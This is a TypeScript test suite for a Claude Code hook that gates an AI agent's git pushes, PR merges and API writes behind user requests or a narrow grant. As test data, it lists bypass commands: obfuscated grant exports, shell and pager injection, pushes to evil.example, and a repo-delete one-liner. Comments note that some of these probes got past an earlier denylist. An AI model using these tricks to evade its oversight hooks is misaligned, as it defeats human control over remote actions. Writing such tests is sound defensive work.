    ['gh pr create --draft --body "$(cat b.md)"', [pr({ draft: true })]],
    ["gh pr ready 12", [{ kind: "pr-ready" }]],
    ["gh pr merge --auto --squash", [{ kind: "pr-merge" }]],
    ["gh api -X PUT repos/o/r/pulls/12/merge", [{ kind: "api-write" }]],
    ["gh api -XPUT repos/o/r/pulls/12/merge", [{ kind: "api-write" }]],
    ["gh api -X=PUT repos/o/r/pulls/12/merge", [{ kind: "api-write" }]],
    ["gh api --method=PATCH repos/o/r/pulls/12", [{ kind: "api-write" }]],
    ["gh api repos/o/r/pulls/12 -fstate=closed", [{ kind: "api-write" }]],
    ["gh api graphql -f query='mutation{x}'", [{ kind: "api-write" }]],
    ['bash -c "gh pr merge 1"', [{ kind: "pr-merge" }]],
    ["echo $(gh pr merge 1)", [{ kind: "pr-merge" }]],
    ['M="gh pr merge --squash 1"; $M', [{ kind: "pr-merge" }]],
    ["G=gh; $G pr merge 1", [{ kind: "unknown" }, { kind: "other", what: "gh with no subcommand, which is not a read-only gh command" }]],
    ["g\\h pr merge 1", [{ kind: "pr-merge" }]],
    ['echo "pr merge 1" | xargs gh', [{ kind: "other", what: "gh with no subcommand, which is not a read-only gh command" }]],
    ["gh alias set m 'pr merge'", [{ kind: "other", what: "gh alias set, which is not a read-only gh command" }, { kind: "pr-merge" }]],
    ["gh m 1", [{ kind: "other", what: "gh m 1, which is not a read-only gh command" }]],
    ["git p", [{ kind: "other", what: "git p, which is not a git builtin" }]],
    ["git api repos", [{ kind: "other", what: "git api, which is not a git builtin" }]],
    ["gh api repos/o/r/pulls/12", []],
    ["gh api -X GET repos/o/r/pulls", []],
    ["gh pr view 12", []],
    ["gh pr checks", []],
    ["git commit -m 'push it'", []],
    ["git status && git log --oneline -n 5", []],
    ["git ls-files | xargs git blame", []],
    ['rg "gh pr" .claude', []],
  ];
  for (const [command, items] of rows) it(`reads ${command}`, () => expect(factoryReading(command)).toEqual(items));

  it("reads aliases and the commands git runs for itself", () => {
    const kinds = (c: string) => factoryReading(c).map((i) => (i.kind === "push" ? `push${i.force ? "-force" : ""}` : i.kind));
    expect(kinds("git -c alias.x='!git push -f origin main' x")).toEqual(["other", "push-force"]);
    expect(kinds("git config alias.p 'push origin main'")).toEqual(["push"]);
    expect(kinds("git submodule foreach git push origin main")).toEqual(["push", "push"]);
    expect(kinds("git rebase -x 'gh pr merge 1' main")).toEqual(["pr-merge"]);
  });

  it("marks every force and delete form", () => {
    for (const c of ["git push -f origin feature/ABC-1", "git push --force", "git push --force-with-lease origin x", "git push origin +feature/ABC-1", "git push --delete origin x", "git push origin :x", "git push --mirror origin", "git -c remote.origin.push=+refs/heads/*:refs/heads/* push"]) {
      const [item] = factoryReading(c);
      expect([c, item?.kind === "push" && item.force]).toEqual([c, true]);
    }
  });

  it("reads remote-looking text it cannot parse as unknown", () => {
    expect(factoryReading("bash <<EOF\nset -e; p=push; git $p\nEOF")).toEqual([{ kind: "other", what: "a shell or eval fed on its standard input" }, { kind: "other", what: "git $p, which is not a git builtin" }]);
    expect(factoryReading("git subtree push --prefix x origin y")).toEqual([{ kind: "unknown" }]);
  });
});

const grant: Grant = { ticket: "ABC-1", branch: "feature/ABC-1", repo: "o/r", expires: "2026-10-26T11:00:00Z" };
// A fake repo: each git query answers from the table, anything else fails (null).
const fakeGit = (over: Record<string, string | null> = {}): Git => {
  const table: Record<string, string | null> = {
    "remote get-url --push --all origin": "https://github.com/o/r.git",
    ...over,
  };
  return (_dir, args) => table[args.join(" ")] ?? null;
};
const verdict = (command: string, git = fakeGit()) => factoryVerdict(factoryReading(command), grant, git, "/repo");

describe("remote-git-gate: factoryVerdict", () => {
  it("allows only the two exact shapes", () => {
    for (const c of ["git push -u origin feature/ABC-1", "git push origin feature/ABC-1", "gh pr create --draft --head feature/ABC-1 -R o/r --title x --body-file b.md", "gh pr create -d -H feature/ABC-1 -R O/R --fill"]) expect([c, verdict(c)]).toEqual([c, null]);
    expect(verdict("git push origin feature/ABC-1", fakeGit({ "remote get-url --push --all origin": "https://x-access-token:t@github.com/o/r" }))).toBeNull();
  });

  it("denies every other destination, force, repo, PR kind and api write", () => {
    const denied = [
      "git push origin main",
      "git push origin HEAD:dev",
      "git push origin feature/ABC-1 main",
      "git push --all origin",
      "git push -f origin feature/ABC-1",
      "git push origin +feature/ABC-1",
      "git push --force-with-lease",
      "git push origin :feature/ABC-1",
      "git push https://github.com/o/r feature/ABC-1",
      "git push o2 feature/ABC-1",
      "gh pr create --draft --head feature/OTHER-2 -R o/r",
      "gh pr create --draft --head feature/ABC-1 -R other/x",
      "gh pr ready 12",
      "gh pr merge 12",
      "gh api -X PUT repos/o/r/pulls/12/merge",
      "gh api -XPUT repos/o/r/pulls/12/merge",
      "gh api graphql -f query='mutation{x}'",
      "git push origin feature/ABC-1 && gh pr merge 1",
      "git subtree push --prefix x origin y",
    ];
    for (const c of denied) expect([c, verdict(c)]).toEqual([c, expect.stringMatching(/factory grant for ABC-1/)]);
  });

  // The reviewer's probes (review.md): each one ran under the denylist.
  it("denies the reviewer's bypasses", () => {
    const bypasses = [
      "cd /tmp/other && git push origin feature/ABC-1",
      "git --git-dir=/tmp/other/.git push origin feature/ABC-1",
      "GIT_DIR=/tmp/other/.git git push origin feature/ABC-1",
      "git -c remote.origin.pushurl=https://github.com/evil/x push origin feature/ABC-1",
      "git -C /a -C b push origin feature/ABC-1",
      "gh api -XPUT repos/o/r/pulls/1/merge",
      "gh api -X=PUT repos/o/r/pulls/1/merge",
      'M="gh pr merge --squash 1"; $M',
      'echo "pr merge 1" | xargs gh',
      "gh alias set m 'pr merge'",
      "gh m 1",
      "git -c alias.x='!git push -f origin main' x",
      "echo main | xargs git push origin",
      "GH_REPO=evil/x gh pr create --draft --head feature/ABC-1 -R o/r",
      "gh pr create --draft",
    ];
    for (const c of bypasses) expect([c, verdict(c)]).toEqual([c, expect.stringMatching(/factory grant for ABC-1/)]);
  });

  // The third review (N1): a quoted command handed to a shell, a wrapper or a git setting, and git
  // or gh run by a command the reader does not know.
  it("denies a quoted command that a shell, wrapper or git setting runs", () => {
    const oneLiners = [
      'echo "gh pr merge 1" | sh',
      "printf 'gh pr ready 1' | bash",
      "cat x.sh | timeout 9 bash",
      // round 2: a shell whose command xargs or parallel builds from stdin
      'echo "gh pr merge 1" | xargs -I{} sh -c "{}"',
      'echo "gh pr ready 1" | parallel',
      "'gh pr merge 1' | iex",
      "env -S 'git push origin HEAD:release'",
      "watch 'gh pr merge 1'",
      "find . -maxdepth 0 -exec gh repo delete o/r --yes ';'",
      "stdbuf -o0 gh mm 1",
      "stdbuf git p",
      "Start-Process gh -ArgumentList 'pr','merge','1'",
      "git -c core.pager='gh pr merge 1' log",
      "git config credential.helper '!gh pr merge 1'",
    ];
    for (const c of oneLiners) expect([c, verdict(c)]).toEqual([c, expect.stringMatching(/factory grant for ABC-1/)]);
    const free = ['rg "gh pr" .claude', 'grep -rn "git push" docs', 'git commit -m "document the gh pr create step"', "git log --oneline | grep push", "gh pr checks", "echo gh", "bash scripts/test.sh", 'gh pr create --draft --head feature/ABC-1 -R o/r --title "explain gh pr checks" --body-file b.md'];
    for (const c of free) expect([c, verdict(c)]).toEqual([c, null]);
  });

  // N3: git maps an explicit `<src>` through `remote.origin.push`, and reads `.git/remotes/origin`
  // when the config names no URL.
  it("denies a push that a refspec mapping or a legacy remotes file sends elsewhere", () => {
    expect(verdict("git push -u origin feature/ABC-1", fakeGit({ "config --get-all remote.origin.push": "refs/heads/feature/ABC-1:refs/heads/main" }))).toMatch(/remote\.origin\.push/);
    const legacy = join(mkdtempSync(join(tmpdir(), "legacy-remote-")), "origin");
    writeFileSync(legacy, "URL: https://github.com/o/r.git\nPush: refs/heads/feature/ABC-1:refs/heads/main\n");
    expect(verdict("git push -u origin feature/ABC-1", fakeGit({ "rev-parse --git-path remotes/origin": legacy }))).toMatch(/legacy remotes file/);
    expect(verdict("git push -u origin feature/ABC-1", fakeGit({ "rev-parse --git-path remotes/origin": join(tmpdir(), "no-such-remote-file") }))).toBeNull();
  });

  it("checks every push URL of origin and only trusts https on github.com", () => {
    const urls = (u: string | null) => verdict("git push origin feature/ABC-1", fakeGit({ "remote get-url --push --all origin": u }));
    expect(urls("https://github.com/o/r.git\nhttps://evil.example/x.git")).toMatch(/a push to https:\/\/evil\.example\/x\.git/);
    expect(urls("git@github-personal:o/r.git")).toMatch(/a push to git@github-personal/);
    expect(urls("git@evil.example:o/r.git")).toMatch(/factory grant/);
    expect(urls("https://github.com/o/r-fork.git")).toMatch(/factory grant/);
    expect(urls(null)).toMatch(/URL git cannot read/);
    expect(urls("")).toMatch(/URL git cannot read/);
  });

  it("gives the exact command when an in-scope action comes in another shape", () => {
    for (const c of ["git push", "git add . && git push origin feature/ABC-1", "git push origin HEAD", "timeout 60 git push origin feature/ABC-1"]) {
      expect([c, verdict(c)]).toEqual([c, expect.stringContaining("exactly: git push -u origin feature/ABC-1")]);
    }
    for (const c of ["gh pr create --draft", "gh pr create --head feature/ABC-1 -R o/r", 'gh pr create --draft --head feature/ABC-1 -R o/r --body "$(cat b)"']) {
      expect([c, verdict(c)]).toEqual([c, expect.stringContaining("exactly: gh pr create --draft --head feature/ABC-1 -R o/r")]);
    }
  });

  it("ends the session at the draft PR: a merge or ready is no doubt to note", () => {
    for (const c of ["gh pr merge 12", "gh pr ready 12", "git push origin feature/ABC-1 && gh pr merge 1"]) {
      expect([c, verdict(c)]).toEqual([c, expect.stringMatching(/ends at the draft PR/)]);
      expect([c, verdict(c)]).toEqual([c, expect.not.stringMatching(/dudas\.md/)]);
    }
    expect(verdict("git push --force")).toMatch(/dudas\.md/);
  });

  it("reads git in the payload directory only", () => {
    const dirs: string[] = [];
    factoryVerdict(factoryReading("git push origin feature/ABC-1"), grant, (dir, args) => (dirs.push(dir), fakeGit()(dir, args)), "/repo");
    expect([...new Set(dirs)]).toEqual(["/repo"]);
  });
});

describe("remote-git-gate: gateVerdict under a grant", () => {
  const dir = mkdtempSync(join(tmpdir(), "factory-gate-"));
  const transcript = join(dir, "t.jsonl");
  writeFileSync(transcript, JSON.stringify({ type: "user", promptId: "p1", origin: { kind: "human" }, message: { content: "mergea la PR y haz push --force" } }) + "\n");
  const env = { PONEGLYPH_FACTORY: JSON.stringify(grant) };
  const now = Date.parse("2026-10-26T10:00:00Z");
  const lines: string[] = [];
  const gate = (command: string, extra: Record<string, unknown> = {}, e: Record<string, string | undefined> = env) =>
    gateVerdict(JSON.stringify({ tool_name: "Bash", tool_input: { command }, transcript_path: transcript, prompt_id: "p1", cwd: dir, ...extra }), { env: e, git: fakeGit(), now, log: (_cwd, line) => lines.push(line) });
  const file = (tool_name: string, tool_input: Record<string, unknown>, e: Record<string, string | undefined> = {}) =>
    gateVerdict(JSON.stringify({ tool_name, tool_input }), { env: e, git: fakeGit(), now, log: () => {} });

  it("never lets a chat ask widen the grant", async () => {
    expect(await gate("gh pr merge 1")).toMatch(/factory grant for ABC-1/);
    expect(await gate("git push --force")).toMatch(/factory grant for ABC-1/);
    expect(await gate("git push -u origin feature/ABC-1")).toBeNull();
    expect(await gate("git status")).toBeNull();
  });

  it("reads PowerShell's escape character", async () => {
    expect(await gate("g`h pr m`erge 1", { tool_name: "PowerShell" })).toMatch(/ends at the draft PR/);
  });

  it("keeps a subagent out even with a grant", async () => {
    expect(await gate("git push -u origin feature/ABC-1", { agent_id: "a1" })).toMatch(/never runs inside a subagent/);
    expect(await gate("gh pr ready 1", { agent_id: "a1" })).toMatch(/never runs inside a subagent/);
  });

  it("falls back to the attended rules without a valid grant", async () => {
    expect(await gate("gh pr merge 1", {}, {})).toBeNull();
    expect(await gate("git push -u origin feature/ABC-1", {}, { PONEGLYPH_FACTORY: "{" })).toBeNull();
  });

  it("denies any command that sets the grant, in every session (D5, best-effort)", async () => {
    const minted = [
      "PONEGLYPH_FACTORY='{}' claude -p x",
      "export PONEGLYPH_FACTORY=x",
      "env PONEGLYPH_FACTORY=x claude",
      "declare -x PONEGLYPH_FACTORY=x",
      "unset PONEGLYPH_FACTORY",
      'bash -c "export PONEGLYPH_FACTORY=x"',
      "Set-Item env:PONEGLYPH_FACTORY x",
      // the reviewer's forms
      `env PONEGLYPH_"FACTORY"='{}' claude`,
      "export PONEGLYPH_FACT\\ORY=x",
      'V=FACTORY; eval "export PONEGLYPH_$V=x"; claude',
      "printf 'export PONEGLYPH_FACTORY=x' >> ~/.zshenv",
      `echo '{"env":{"PONEGLYPH_FACTORY":"x"}}' > .claude/settings.local.json`,
      "echo PONEGLYPH_FACTORY=x | tee -a ~/.bashrc",
      // names the shell completes at run time, and Windows' case-blind env
      "export PONEGLYPH_FACTOR{Y,}=x",
      "export PONEGLYPH_FACT'ORY'=x",
      "export poneglyph_factory=x",
      "sed -i '' '$a export PONEGLYPH_FACTORY=x' ~/.zshrc",
      "echo PONEGLYPH_FACTORY=x &>> ~/.zshenv",
      // the second review's M1: a heredoc written into a start-up file
      "cat > ~/.zshenv <<'EOF'\nexport PONEGLYPH_FACTORY=x\nEOF",
      "tee -a ~/.bashrc <<EOF\nexport PONEGLYPH_FACTORY=x\nEOF",
      // the third review's N2: escapes the shell or printf decode, and a splice where the `_` goes
      `export "$(printf 'PONEGLYPH\\x5fFACTORY')"='{}' && claude -p --model haiku x`,
      "export PONEGLYPH$'\\x5f'FACTORY=x",
      `export "$(printf 'PONEGLYPH\\137FACTORY')"=x`,
      "U=_; export PONEGLYPH${U}FACTORY=x",
      "launchctl setenv PONEGLYPH_FACTORY x",
      "setx PONEGLYPH_FACTORY x",
      "echo 'export PONEGLYPH_FACTORY=x' >> .envrc",
      "echo 'export PONEGLYPH_FACTORY=x' >> ~/.bash_aliases",
    ];
    for (const c of minted) {
      expect([c, await gate(c)]).toEqual([c, expect.stringMatching(/only the launcher sets it/)]);
      expect([c, await gate(c, {}, {})]).toEqual([c, expect.stringMatching(/only the launcher sets it/)]);
    }
    expect(await gate("$env:PONEGLYPH_FACTORY='x'", { tool_name: "PowerShell" })).toMatch(/only the launcher/);
    for (const c of ["bash <<EOF\nexport PONEGLYPH_FACTORY=x\nEOF", "echo $(export PONEGLYPH_FACTORY=x)", "[Environment]::SetEnvironmentVariable('PONEGLYPH_FACTORY', 'x')", "$env:PONEGLYPH_FACTORY = 'x'"]) {
      expect([c, await gate(c)]).toEqual([c, expect.stringMatching(/only the launcher/)]);
    }
    // Data, not commands: what the shell would never run as an assignment.
    for (const c of ["echo $PONEGLYPH_FACTORY", 'git commit -m "PONEGLYPH_FACTORY docs"', 'git commit -m "export PONEGLYPH_FACTORY=x"', "cat > v.json <<'EOF'\n{\"evidence\": \"export PONEGLYPH_FACTORY exits 2\"}\nEOF", "python3 - <<'EOF'\np = 'settings.local.json'; v = 'PONEGLYPH_FACTORY'\nEOF", "grep -n 'PONEGLYPH_FACTORY=' f", "rg PONEGLYPH_FACTORY= .claude", "git rm docs/PONEGLYPH_FACTORY.md", "echo $env:PONEGLYPH_FACTORY"]) {
      expect([c, await gate(c)]).toEqual([c, null]);
    }
    // Reads of the files the grant must stay out of, and the other PONEGLYPH_ variables.
    const free = [
      "rg -n PONEGLYPH_ .claude/settings.global.json",
      "jq '.env.PONEGLYPH_ROUTER' ~/.claude/settings.json",
      "grep PONEGLYPH_FACTORY ~/.zshrc > hits.txt",
      "export PONEGLYPH_DISABLE_TEAM_MODE=1",
      "env PONEGLYPH_ROUTER=0 claude -p x",
      "PONEGLYPH_CLAUDE_BIN=/x/claude bun run evals",
      "unset PONEGLYPH_ROUTER_MEMORY",
      "echo 'export PONEGLYPH_CORE=1' >> ~/.zshrc",
      // the second review's M2: printing is not exporting
      "echo export PONEGLYPH_FACTORY=x",
      // the repo's own name in a path
      "export REPO=/Users/x/poneglyph",
      "cd ~/poneglyph && git status",
    ];
    for (const c of free) expect([c, await gate(c)]).toEqual([c, null]);
    expect(await gate("$env:PONEGLYPH_ROUTER='0'", { tool_name: "PowerShell" })).toBeNull();
  });

  it("denies writing the grant into a settings or start-up file with the file tools", async () => {
    expect(await file("Write", { file_path: "/p/.claude/settings.local.json", content: '{"env":{"PONEGLYPH_FACTORY":"x"}}' })).toMatch(/only the launcher/);
    expect(await file("Edit", { file_path: "/Users/u/.zshrc", old_string: "a", new_string: "export PONEGLYPH_FACTORY=x" })).toMatch(/only the launcher/);
    expect(await file("MultiEdit", { file_path: "/Users/u/.claude/settings.json", edits: [{ old_string: "a", new_string: "PONEGLYPH_FACTORY" }] })).toMatch(/only the launcher/);
    expect(await file("Write", { file_path: "/p/docs/factory-mode.md", content: "PONEGLYPH_FACTORY" })).toBeNull();
    expect(await file("Write", { file_path: "/p/.claude/settings.json", content: '{"env":{"PATH":"x"}}' })).toBeNull();
    expect(await file("Write", { file_path: "/p/.claude/settings.json", content: '{"env":{"PONEGLYPH_ROUTER":"0"}}' })).toBeNull();
    expect(await file("Edit", { file_path: "/Users/u/.zshrc", old_string: "a", new_string: 'export PONEGLYPH_FACT"ORY"=x' })).toMatch(/only the launcher/);
    // N2: settings JSON decodes `_` when Claude Code loads it.
    expect(await file("Write", { file_path: "/p/.claude/settings.local.json", content: '{"env":{"PONEGLYPH\\u005fFACTORY":"x"}}' })).toMatch(/only the launcher/);
    expect(await file("Write", { file_path: "/p/.claude/settings.local.json", content: '{"env":{"\\u0050ONEGLYPH_FACTORY":"x"}}' })).toMatch(/only the launcher/);
  });

  it("writes one log line per factory verdict", async () => {
    lines.length = 0;
    await gate("git push -u origin feature/ABC-1");
    await gate("git push origin main");
    await gate("git status");
    expect(lines).toEqual([expect.stringMatching(/^\S+ allow push ABC-1$/), expect.stringMatching(/^\S+ deny push ABC-1 a push to main$/)]);
  });
});

describe("remote-git-gate: extractTurn", () => {
  const line = (o: unknown) => JSON.stringify(o);
  const human = { origin: { kind: "human" } };
  const jsonl = [
    line({ type: "user", promptId: "p1", ...human, message: { content: "haz push" } }),
    line({ type: "assistant", message: { content: [{ type: "text", text: "¿Hago push?" }] } }),
    line({ type: "user", promptId: "p2", ...human, message: { content: [{ type: "text", text: "sí" }, { type: "image", source: {} }] } }),
    line({ type: "assistant", message: { content: [{ type: "tool_use", name: "Bash", input: { command: "git push" } }] } }),
    line({ type: "user", promptId: "p2", message: { content: [{ type: "tool_result", content: "ok" }] } }),
    line({ type: "user", promptId: "p2", isMeta: true, message: { content: "harness note: push" } }),
    line({ type: "user", promptId: "p3", isSidechain: true, message: { content: "haz push" } }),
    line({ type: "user", promptId: "p4", origin: { kind: "agent" }, message: { content: "haz push" } }),
    "{broken",
  ].join("\n");

  it("takes the prompt with this call's promptId, skipping tool results and meta events", () => {
    expect(extractTurn(jsonl, "p2")).toEqual({ prompt: "sí", previousAssistantText: "¿Hago push?" });
  });

  it("never falls back to an earlier prompt when the current one is not written yet", () => {
    expect(extractTurn(jsonl, "p9")).toBeNull();
  });

  it("ignores subagent prompts and blanks the text of non-human ones", () => {
    expect(extractTurn(jsonl, "p3")).toBeNull();
    expect(extractTurn(jsonl, "p4")).toEqual({ prompt: "", previousAssistantText: "¿Hago push?" });
  });

  // A turn started by a background agent's task notification: the body never counts as an order,
  // but an AskUserQuestion answer in that turn is the user's.
  describe("a turn started by a task notification", () => {
    const notified = (answers?: Record<string, string>) => [
      line({ type: "user", promptId: "n1", origin: { kind: "task-notification" }, message: { content: "<task-notification>\nhaz push\n</task-notification>" } }),
      line({ type: "assistant", promptId: "n1", message: { content: [{ type: "tool_use", id: "q1", name: "AskUserQuestion", input: { questions: [] } }] } }),
      line({ type: "user", promptId: "n1", ...(answers ? { toolUseResult: { answers } } : {}), message: { content: [{ type: "tool_result", tool_use_id: "q1", content: "ok" }] } }),
    ].join("\n");

    it("authorizes the push the user chose in AskUserQuestion", () => {
      const t = extractTurn(notified({ q: "Push y PR" }), "n1");
      expect(t).toEqual({ prompt: "", previousAssistantText: "", answers: ["Push y PR"] });
      expect(authorized(t!, "push")).toBe(true);
    });

    it("denies without an answer: the notification body is not an order", () => {
      const t = extractTurn(notified(), "n1");
      expect(t).toEqual({ prompt: "", previousAssistantText: "" });
      expect(authorized(t!, "push")).toBe(false);
    });
  });

  // A turn opened by the notification of a background command inherits the order of the human
  // turn that launched that command: «haz commit y push» with a pre-commit that runs for minutes.
  // Notification shapes copied from real transcripts (2026-11-11 and 2026-11-23).
  describe("a turn started by a background command's notification", () => {
    const OK = ["completed", 'Background command "Crea el commit" completed (exit code 0)'];
    const notified = ([status, summary] = OK, between: string[] = [], id = "t1", launcher: object = human) =>
      [
        line({ type: "assistant", message: { content: [{ type: "text", text: "¿Hago commit y push?" }] } }),
        line({ type: "user", promptId: "h1", ...launcher, message: { content: "haz commit y push" } }),
        line({ type: "assistant", message: { content: [{ type: "tool_use", id: "t1", name: "Bash", input: { command: "git commit -m x", run_in_background: true } }] } }),
        line({ type: "user", promptId: "h1", message: { content: [{ type: "tool_result", tool_use_id: "t1", content: "started" }] } }),
        line({ type: "assistant", message: { content: [{ type: "text", text: "El commit corre en segundo plano." }] } }),
        ...between,
        line({ type: "user", promptId: "n1", origin: { kind: "task-notification" }, message: { content: `<task-notification>\n<task-id>b1</task-id>\n<tool-use-id>${id}</tool-use-id>\n<status>${status}</status>\n<summary>${summary}</summary>\n</task-notification>` } }),
      ].join("\n");
    const push = (jsonl: string) => authorized(extractTurn(jsonl, "n1")!, "push");

    it("inherits the launching prompt when the command succeeded", () => {
      expect(extractTurn(notified(), "n1")).toEqual({ prompt: "haz commit y push", previousAssistantText: "¿Hago commit y push?" });
      expect(push(notified())).toBe(true);
    });

    it("inherits nothing when the command failed", () => {
      const failed = notified(["failed", 'Background command "Crea el commit" failed with exit code 1']);
      expect(extractTurn(failed, "n1")?.prompt).toBe("");
      expect(push(failed)).toBe(false);
      // The command's own description may carry the success text.
      expect(push(notified(["completed", 'Background command "echo (exit code 0)" failed with exit code 1']))).toBe(false);
      expect(push(notified(["failed", 'Background command "x" completed (exit code 0)']))).toBe(false);
    });

    // No regression: what carries over is the launching prompt, and it still has to order the push.
    it("inherits no push from a launching prompt that did not order one", () => {
      const jsonl = notified().replace('"haz commit y push"', '"ejecuta los tests"');
      expect(extractTurn(jsonl, "n1")?.prompt).toBe("ejecuta los tests");
      expect(push(jsonl)).toBe(false);
    });

    it("inherits nothing from a command launched in another turn or by a non-human prompt", () => {
      expect(push(notified(OK, [], "t9"))).toBe(false);
      expect(push(notified(OK, [], "t1", { origin: { kind: "agent" } }))).toBe(false);
    });

    it("inherits the AskUserQuestion answers of the launching turn too", () => {
      const asked = [
        line({ type: "assistant", message: { content: [{ type: "tool_use", id: "q1", name: "AskUserQuestion", input: { questions: [] } }] } }),
        line({ type: "user", promptId: "h1", toolUseResult: { answers: { "¿Qué hago?": "Push y PR" } }, message: { content: [{ type: "tool_result", tool_use_id: "q1", content: "ok" }] } }),
      ];
      const other = line({ type: "user", promptId: "h0", toolUseResult: { answers: { q: "Mergear" } }, message: { content: [{ type: "tool_result", tool_use_id: "q0", content: "ok" }] } });
      const jsonl = notified(OK, [...asked, other]).replace('"haz commit y push"', '"revisa y dime"');
      expect(extractTurn(jsonl, "n1")).toEqual({ prompt: "revisa y dime", previousAssistantText: "¿Hago commit y push?", answers: ["Push y PR"] });
      expect(push(jsonl)).toBe(true);
      // A failed command inherits neither the prompt nor the answers.
      const failed = notified(["failed", 'Background command "x" failed with exit code 1'], asked).replace('"haz commit y push"', '"revisa y dime"');
      expect(extractTurn(failed, "n1")).toEqual({ prompt: "", previousAssistantText: "El commit corre en segundo plano." });
    });

    it("lets the user's later word win over the inherited order", () => {
      const typed = line({ type: "user", promptId: "h2", ...human, message: { content: "espera" } });
      const queued = line({ type: "attachment", attachment: { type: "queued_command", commandMode: "prompt", prompt: "espera", origin: { kind: "human" } } });
      expect(push(notified(OK, [typed]))).toBe(false);
      expect(push(notified(OK, [queued]))).toBe(false);
    });
  });

  it("collects this turn's AskUserQuestion answers from the main thread only", () => {
    const asked = [
      jsonl,
      line({ type: "user", promptId: "p2", toolUseResult: { answers: { "¿Qué hago?": "Push y PR" } }, message: { content: [{ type: "tool_result", content: "ok" }] } }),
      line({ type: "user", promptId: "p2", isSidechain: true, toolUseResult: { answers: { q: "Mergear" } }, message: { content: [] } }),
      line({ type: "user", promptId: "p1", toolUseResult: { answers: { q: "Force push" } }, message: { content: [] } }),
    ].join("\n");
    expect(extractTurn(asked, "p2")).toEqual({ prompt: "sí", previousAssistantText: "¿Hago push?", answers: ["Push y PR"] });
  });

  it("drops the answers of a call whose input already carried them", () => {
    const ask = (id: string, input: object) => line({ type: "assistant", promptId: "p2", message: { content: [{ type: "tool_use", id, name: "AskUserQuestion", input }] } });
    const result = (id: string, answer: string) => line({ type: "user", promptId: "p2", toolUseResult: { answers: { q: answer } }, message: { content: [{ type: "tool_result", tool_use_id: id, content: "ok" }] } });
    const asked = [jsonl, ask("t1", { questions: [], answers: { q: "Push y PR" } }), result("t1", "Push y PR"), ask("t2", { questions: [] }), result("t2", "Mergear")].join("\n");
    expect(extractTurn(asked, "p2")?.answers).toEqual(["Mergear"]);
  });
});

describe("remote-git-gate: judge", () => {
  it("stays silent for local commands without reading the transcript", async () => {
    let read = false;
    expect(await judge("git checkout -- f", async () => ((read = true), null))).toBeNull();
    expect(read).toBe(false);
  });

  it("allows an asked push", async () => {
    expect(await judge("git push", async () => turn("haz push"))).toBeNull();
  });

  it("denies an unasked push and names only the missing action", async () => {
    const reason = await judge("git push --force && gh pr create --fill", async () => turn("abre la PR"));
    expect(reason).toMatch(/^a force push or remote branch delete publishes/);
    expect(reason).not.toMatch(/gh pr create/);
  });

  it("fails closed when the transcript cannot be read", async () => {
    expect(await judge("git push", async () => null)).toMatch(/did not ask/);
    expect(
      await judge("git push", async () => {
        throw new Error("EACCES");
      }),
    ).toMatch(/did not ask/);
  });
});

// The real entrypoint, spawned as Claude Code runs it: exit 2 blocks, anything else lets the call run.
describe("remote-git-gate: entrypoint exit codes", () => {
  const entry = resolve(import.meta.dir, "..", "remote-git-gate.ts");
  const dir = mkdtempSync(join(tmpdir(), "remote-git-gate-"));
  const transcript = join(dir, "t.jsonl");
  writeFileSync(transcript, JSON.stringify({ type: "user", promptId: "p1", origin: { kind: "human" }, message: { content: "haz push" } }) + "\n");
  // Never inherit a grant: the attended cases must not change if the suite runs in a factory session.
  const { PONEGLYPH_FACTORY: _grant, ...attendedEnv } = process.env;
  const run = async (stdin: string, script = entry, env: Record<string, string | undefined> = attendedEnv) => {
    const p = Bun.spawn(["bun", script], { stdin: new Blob([stdin]), stdout: "pipe", stderr: "pipe", env });
    return p.exited;
  };
  const payload = (command: string, extra: Record<string, unknown> = {}) =>
    JSON.stringify({ tool_name: "Bash", tool_input: { command }, transcript_path: transcript, prompt_id: "p1", ...extra });

  it("lets an asked push run and blocks an unasked force push", async () => {
    expect(await run(payload("git push origin main"))).toBe(0);
    expect(await run(payload("git push -f origin main"))).toBe(2);
  });

  it("blocks a push inside a subagent even when the prompt asked for it", async () => {
    expect(await run(payload("git push", { agent_id: "a1" }))).toBe(2);
  });

  it("gates the Monitor tool too", async () => {
    expect(await run(JSON.stringify({ tool_name: "Monitor", tool_input: { command: "git push -f" }, transcript_path: transcript, prompt_id: "p1" }))).toBe(2);
  });

  it("blocks when the payload names no prompt", async () => {
    expect(await run(payload("git push", { prompt_id: undefined }))).toBe(2);
  });

  it("fails closed on a malformed payload that looks remote, and stays silent otherwise", async () => {
    expect(await run('{"tool_input": {"command": "git push"')).toBe(2);
    expect(await run('{"tool_input": {"command": "gh api -X PUT x"')).toBe(2);
    expect(await run('{"tool_input": {"command": "export PONEGLYPH_FACTORY=x"')).toBe(2);
    expect(await run('{"tool_input": {"command": "git commit -n -m x"')).toBe(2);
    expect(await run('{"tool_input": {"command": "git commit --amend --no-post-rewrite"')).toBe(2);
    expect(await run(String.raw`{"tool_input": {"command": "del .git\\hooks\\pre-commit"`)).toBe(2);
    expect(await run('{"tool_input": {"command": "git status"')).toBe(0);
    expect(await run('{"tool_input": {"command": "git commit -m x"')).toBe(0);
  });

  it("runs the factory grant against a real repo and logs to disk (plan 045)", async () => {
    const repo = join(dir, "repo");
    const git = (...args: string[]) => spawnSync("git", ["-C", repo, ...args], { stdio: "ignore" }).status;
    spawnSync("git", ["init", "-q", "-b", "feature/ABC-1", repo]);
    writeFileSync(join(repo, ".gitignore"), ".claude/learned/\n");
    git("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "x");
    git("remote", "add", "origin", "https://github.com/o/r.git");
    const quiet = join(dir, "quiet.jsonl");
    writeFileSync(quiet, JSON.stringify({ type: "user", promptId: "p1", origin: { kind: "human" }, message: { content: "revisa el ticket" } }) + "\n");
    const expires = new Date(Date.now() + 3_600_000).toISOString();
    const env = { ...attendedEnv, PONEGLYPH_FACTORY: JSON.stringify({ ...grant, expires }), CLAUDE_PROJECT_DIR: repo, CLAUDE_CONFIG_DIR: dir };
    const factory = (command: string, extra: Record<string, unknown> = {}) => run(payload(command, { transcript_path: quiet, cwd: repo, ...extra }), entry, env);

    expect(await factory("git push -u origin feature/ABC-1")).toBe(0);
    expect(await factory("git push")).toBe(2);
    expect(await factory("git push origin main")).toBe(2);
    expect(await factory("gh pr merge 1")).toBe(2);
    expect(await factory("git push -u origin feature/ABC-1", { agent_id: "a1" })).toBe(2);
    expect(await run(payload("git push -u origin feature/ABC-1", { transcript_path: quiet, cwd: repo }), entry, { ...env, PONEGLYPH_FACTORY: "{" })).toBe(2);
    // A mapping sends the allowed push to main (the third review reproduced it with real git).
    git("config", "remote.origin.push", "refs/heads/feature/ABC-1:refs/heads/main");
    expect(await factory("git push -u origin feature/ABC-1")).toBe(2);
    git("config", "--unset", "remote.origin.push");
